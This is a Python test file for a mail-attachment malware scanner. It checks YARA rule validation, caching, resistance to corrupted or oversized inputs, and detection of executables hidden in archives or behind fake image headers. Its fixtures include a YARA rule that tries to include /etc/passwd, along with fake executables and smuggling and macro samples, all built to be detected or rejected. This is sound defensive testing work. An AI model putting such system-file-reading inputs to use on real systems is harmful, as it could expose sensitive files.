    assert run("suspect") == {"SPAMBUNTU_YARA_SUSPICIOUS"} and run("observation") == {"SPAMBUNTU_YARA_OBSERVED"} and run("suspect", enabled=False) == set()
    assert "SPAMBUNTU_YARA_MALWARE" not in names(files.analyze(s.message([("e.txt", s.EICAR)]), make(yara_conf={"disabled": ["Essai_EICAR"]})))
    broken = make(yara_conf={"custom": [{"name": "cassé", "source": "rule a { condition: inconnu }"}]})
    assert len(broken.yara.errors) == 1 and "cassé" in broken.yara.errors[0] and broken.yara.count == len(yr.catalogue())


@needs_yara
@pytest.mark.parametrize("source,message", [
    ("", "vide"), ("rule a { condition: true", "syntaxe"), ('rule a { strings: $a = "x" condition: $b }', "ligne 1 .*\\$b"), ('rule a {\n condition: true }\ninclude "/etc/passwd"', "Ligne 3 .*include"),
    ('/* */import/**/"cuckoo"\nrule a { condition: true }', "cuckoo"), ('import "magic" rule a { condition: true }', "magic"), ("// rien", "Aucune règle"), ("x" * 300000, "trop long"),
    ("rule c { condition: for all i in (1..900000000): (uint8(i) != 256) }", "lentes"),
])
def test_custom_rules_are_checked_with_a_useful_message(source, message):
    with pytest.raises(yr.YaraError, match=message):
        yr.check_source(source)


@needs_yara
def test_a_valid_set_reports_its_rules():
    answer = yr.check_source('import "pe"\nrule A { meta: severity = "high" condition: pe.is_pe }\nrule B { condition: filesize > 1 }')
    assert [(r["name"], r["severity"]) for r in answer["rules"]] == [("A", "malicious"), ("B", "")]


# ------------------------------------------------------------------ cache et robustesse

def test_cache_is_used_and_invalidated(make, tmp_path):
    cache = files.Cache(str(tmp_path / "cache.db"))
    mail = s.message([("a.docm", s.docm(s.HARMLESS_MACRO))])
    assert files.analyze(mail, make(cache=cache))["cached"] == 0
    second = files.analyze(mail, make(cache=cache, policy={"office_macro": "reject"}))
    assert second["cached"] == 1 and second["action"] == "reject"                         # la politique s'applique au résultat en cache
    assert files.analyze(mail, make(cache=cache, max_depth=2))["cached"] == 0             # une limite change : nouvelle analyse
    assert files.analyze(mail, make(cache=cache, yara_conf={"custom": [{"name": "x", "source": "rule z { condition: false }"}]}))["cached"] == 0
    (tmp_path / "cache.db").write_bytes(b"abime" * 1000)
    assert files.analyze(mail, make(cache=cache))["ok"]


def test_mutated_files_never_break_the_analysis(make):
    """Fichiers abîmés au hasard : toujours un résultat, en temps borné."""
    rng, analyzer = random.Random(2026), make(yara_conf={"enabled": False})
    samples = [("a.docm", s.docm()), ("a.doc", s.doc97()), ("a.xls", s.xls97_xlm()), ("a.pdf", s.pdf_javascript(True)), ("a.lnk", s.lnk()), ("a.rtf", s.rtf_object("Package", s.ole_package("a.js", b"x")[4:])),
               ("a.one", s.onenote(b"abc")), ("a.msg", s.msg("a.exe", s.fake_exe())), ("w.dat", s.tnef("a.exe", s.fake_exe())), ("a.html", s.smuggling(s.fake_exe())), ("a.eml", s.message([("a.exe", s.fake_exe())]))]
    started = time.monotonic()
    for name, data in samples:
        for _ in range(12):
            broken = bytearray(data)
            for _ in range(rng.randint(1, 30)):
                broken[rng.randrange(len(broken))] = rng.randrange(256)
            broken = bytes(broken[: rng.randint(1, len(broken))]) if rng.random() < .4 else bytes(broken)
            assert files.analyze_file(broken, name, analyzer)["ok"]
    assert time.monotonic() - started < 60


@pytest.mark.parametrize("data,name", [
    (b"%PDF-1.4\n" + b"/JS (" * 200000, "a.pdf"), (b"%PDF-1.4\n" + b"stream\n" * 200000, "a.pdf"), (b"<html>" + b"<form action=" * 100000, "a.html"), (b"{\\rtf1" + b"\\objdata " * 50000, "a.rtf"),
    (b"<svg " * 100000, "a.svg"), (b"=" * 2_000_000 + b"|", "a.csv"), (b"[InternetShortcut]\n" + b"URL= " * 100000, "a.url"), (b"\"" + b"A" * 3_000_000, "a.html"),
    (b"begin 644 a\n" * 50000, "a.js"), (b"Chr(" * 300000, "a.vbs"), (b"mot de passe : " * 60000, "a.eml"), (b"-e " * 400000, "a.ps1"),
])
def test_no_pattern_explodes(make, data, name):
    started = time.monotonic()
    files.analyze_file(data, name, make(yara_conf={"enabled": False}))
    up.find_passwords(data.decode("latin-1"))
    assert time.monotonic() - started < 6


def test_allowed_file_does_not_cover_a_neighbour_named_after_it(make):
    """Une dispense porte sur un contenu : un voisin d'archive nommé « notice › facture.exe » n'en profite pas."""
    import hashlib
    notice = b"notice publique"
    analyzer = make(allowed_hashes=[{"sha256": hashlib.sha256(notice).hexdigest(), "note": ""}])
    data = s.zipped({"notice": notice, "notice › facture.exe": b"MZ" + b"\0" * 58 + b"\x40\0\0\0PE\0\0" + b"\0" * 200})
    result = files.analyze_file(data, "doc.zip", analyzer)
    assert result["action"] == "quarantine" and {"SPAMBUNTU_HASH_ALLOWED", "SPAMBUNTU_FILE_TYPE_EXECUTABLE"} <= names(result)


def test_archive_behind_a_fake_picture_header_is_opened(make):
    data = b"GIF89a" + b"\0" * 500 + s.zipped({"facture.exe": s.fake_exe()})
    assert files.analyze_file(data, "doc.zip", make())["action"] == "quarantine"


def test_program_announced_as_the_text_of_the_message(make):
    """Ni nom ni pièce annoncée : le contenu binaire est quand même analysé ; un script cité dans le corps reste du texte."""
    raw = lambda body: b"From: a@b.fr\nMIME-Version: 1.0\nContent-Type: text/plain\nContent-Transfer-Encoding: base64\n\n" + __import__("base64").encodebytes(body)      # noqa: E731
    assert files.analyze(raw(s.zipped({"facture.exe": s.fake_exe()})), make())["action"] == "quarantine"
    for text in (b"#!/bin/sh\necho bonjour\n", "Réunion".encode("utf-16-le"), "会議".encode("iso-2022-jp") * 9, b""):
        assert files.analyze(raw(text), make())["count"] == 0
